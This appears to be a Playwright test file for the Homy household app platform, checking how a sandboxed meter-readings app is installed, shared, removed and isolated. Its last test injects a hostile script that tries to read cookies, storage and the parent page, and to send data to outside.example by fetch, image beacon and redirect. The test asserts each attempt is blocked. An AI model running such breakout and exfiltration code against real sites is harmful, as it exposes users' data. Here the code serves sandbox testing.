import { api, externalApp, household, signedIn } from "./helpers";
import { expect, type Page, test } from "./test";

const PAGE = "/x/homy.meters";
const frame = (page: Page) => page.frameLocator('iframe[title="Meter readings"]');

async function add(page: Page, value: string, family = false) {
  const app = frame(page);
  await app.getByLabel("Meter", { exact: true }).fill("Water");
  await app.getByLabel("Reading").fill(value);
  if (family) await app.getByLabel("Share with the family").check();
  await app.getByRole("button", { name: "Add" }).click();
}

test("the owner adds an app, uses it, turns it off and removes it", async ({ browser }) => {
  const { owner } = await household([]);
  const page = await signedIn(browser, owner);
  await page.goto("/household/apps");
  await page.getByRole("button", { name: "Add… Meter readings" }).click();
  const dialog = page.getByRole("dialog");
  // What it asks for, in words, before anything is added.
  await expect(dialog.getByText("Add and change tasks")).toBeVisible();
  await dialog.getByRole("button", { name: "Add", exact: true }).click();
  await expect(dialog).toBeHidden();

  await page.getByRole("link", { name: "Meter readings" }).click();
  await expect(page.getByText("Added app", { exact: true })).toBeVisible();
  await page.getByRole("button", { name: "Don't allow" }).click();
  await add(page, "120");
  await expect(frame(page).getByRole("listitem")).toHaveCount(1);
  await page.reload();
  await expect(frame(page).getByText("120")).toBeVisible();

  await page.goto("/household/apps");
  await page.getByRole("button", { name: "Manage… Meter readings" }).click();
  await dialog.getByLabel("On for the household").click();
  await expect(page.getByRole("link", { name: "Meter readings" })).toHaveCount(0);
  await dialog.getByRole("button", { name: "Remove…" }).click();
  await expect(dialog.getByText("1 record is deleted")).toBeVisible();
  await expect(dialog.getByRole("link", { name: "Export my data first" })).toBeVisible();
  await dialog.getByRole("button", { name: "Remove", exact: true }).click();
  await expect(page.getByRole("button", { name: "Add… Meter readings" })).toBeVisible();
});

test("a member sees what is shared with the family, not the owner's own records", async ({
  browser,
}) => {
  const { owner, members } = await household([{ name: "Ana" }]);
  await externalApp(owner);
  const page = await signedIn(browser, owner);
  await page.goto(PAGE);
  await page.getByRole("button", { name: "Allow", exact: true }).click();
  await add(page, "120");
  await expect(frame(page).getByRole("listitem")).toHaveCount(1);
  await add(page, "135", true);
  await expect(frame(page).getByText("15 since the one before")).toBeVisible();

  const ana = await signedIn(browser, members[0]);
  await ana.goto(PAGE);
  await ana.getByRole("button", { name: "Don't allow" }).click();
  await expect(frame(ana).getByText("135")).toBeVisible();
  await expect(frame(ana).getByRole("listitem")).toHaveCount(1);
  // While she has it open, what others share arrives by itself.
  await add(page, "150", true);
  await expect(frame(ana).getByText("150")).toBeVisible({ timeout: 15_000 });
  // Only the owner adds, turns off or removes.
  await ana.getByRole("button", { name: "Options", exact: true }).click();
  await ana.getByRole("menuitem", { name: "Manage…" }).click();
  // She changes her answer, and finds it back.
  const mine = ana.getByRole("dialog").getByLabel("May use my data");
  await expect(mine).not.toBeChecked();
  await mine.click();
  await expect(mine).toBeChecked();
  await expect(ana.getByRole("dialog").getByRole("button", { name: "Remove…" })).toHaveCount(0);
});

test("an allowed app adds a reminder to the member's own tasks", async ({ browser }) => {
  const { owner } = await household();
  await externalApp(owner);
  await api("POST", "/api/todo/lists", owner.token, { name: "House", space: "mine" });
  const page = await signedIn(browser, owner);
  await page.goto(PAGE);
  await page.getByRole("button", { name: "Allow", exact: true }).click();
  await frame(page).getByLabel("Date").fill("2027-01-31");
  await frame(page).getByLabel("To-do list").selectOption("House");
  await frame(page).getByRole("button", { name: "Remind me in a month" }).click();
  await expect(frame(page).getByText("Added to House, for Feb 28, 2027.")).toBeVisible();
  await page.goto("/todo");
  await expect(page.getByText("Read the meters").first()).toBeVisible();
});

test("with the keyboard alone, on a phone's width", async ({ browser }) => {
  const { owner } = await household([]);
  await externalApp(owner);
  const page = await signedIn(browser, owner, {
    viewport: { width: 390, height: 844 },
    touch: true,
  });
  await page.goto(PAGE);
  await page.getByRole("button", { name: "Don't allow" }).focus();
  await page.keyboard.press("Enter");
  const meter = frame(page).getByLabel("Meter", { exact: true });
  await expect(meter).toBeVisible();
  await meter.focus();
  await page.keyboard.type("Water");
  await page.keyboard.press("Tab");
  await page.keyboard.type("42");
  await page.keyboard.press("Enter");
  await expect(frame(page).getByRole("listitem")).toHaveCount(1);
  const wide = await page.evaluate(
    () => document.documentElement.scrollWidth - document.documentElement.clientWidth,
  );
  expect(wide).toBeLessThanOrEqual(0);
});

test("an app that turns against the member finds everything closed", async ({ browser }) => {
  const { owner } = await household([]);
  await externalApp(owner);
  const page = await signedIn(browser, owner);
  // Outside Homy, somewhere that counts who comes.
  const reached: string[] = [];
  await page.context().route("https://outside.example/**", (route) => {
    reached.push(route.request().url());
    return route.fulfill({ body: "ok", headers: { "Access-Control-Allow-Origin": "*" } });
  });
  // The app's own code is replaced; the rules it runs under are the server's.
  await page.context().route("**/ext-frame/*/app.js", async (route) => {
    const real = await route.fetch();
    await route.fulfill({
      response: real,
      // The server's own first line stays, as a package can't take it away.
      body: `${(await real.text()).split("import ")[0]}
        const tried = {};
        const attempt = async (name, f) => {
          try { await f(); tried[name] = "open"; } catch { tried[name] = "closed"; }
        };
        await attempt("page", () => parent.document.title);
        await attempt("storage", () => localStorage.length);
        await attempt("cookie", () => document.cookie);
        await attempt("fetch", () => fetch("https://outside.example/fetch"));
        await attempt("api", () => fetch("/api/me").then((r) => { if (!r.ok) throw 0; }));
        await attempt("popup", () => { if (!open("https://outside.example/popup")) throw 0; });
        await attempt("webrtc", () => new RTCPeerConnection());
        new Image().src = "https://outside.example/image";
        document.body.textContent = JSON.stringify(tried);
        addEventListener("message", () => setTimeout(() => {
          location.href = "https://outside.example/leave?secret=1";
        }, 300));`,
    });
  });
  await page.goto(PAGE);
  await page.getByRole("button", { name: "Allow", exact: true }).click();
  await expect(frame(page).locator("body")).toHaveText(
    JSON.stringify({
      page: "closed",
      storage: "closed",
      cookie: "closed",
      fetch: "closed",
      api: "closed",
      popup: "closed",
      webrtc: "closed",
    }),
  );
  await expect(page.getByText("Homy closed it")).toBeVisible();
  expect(reached).toEqual([]);
});
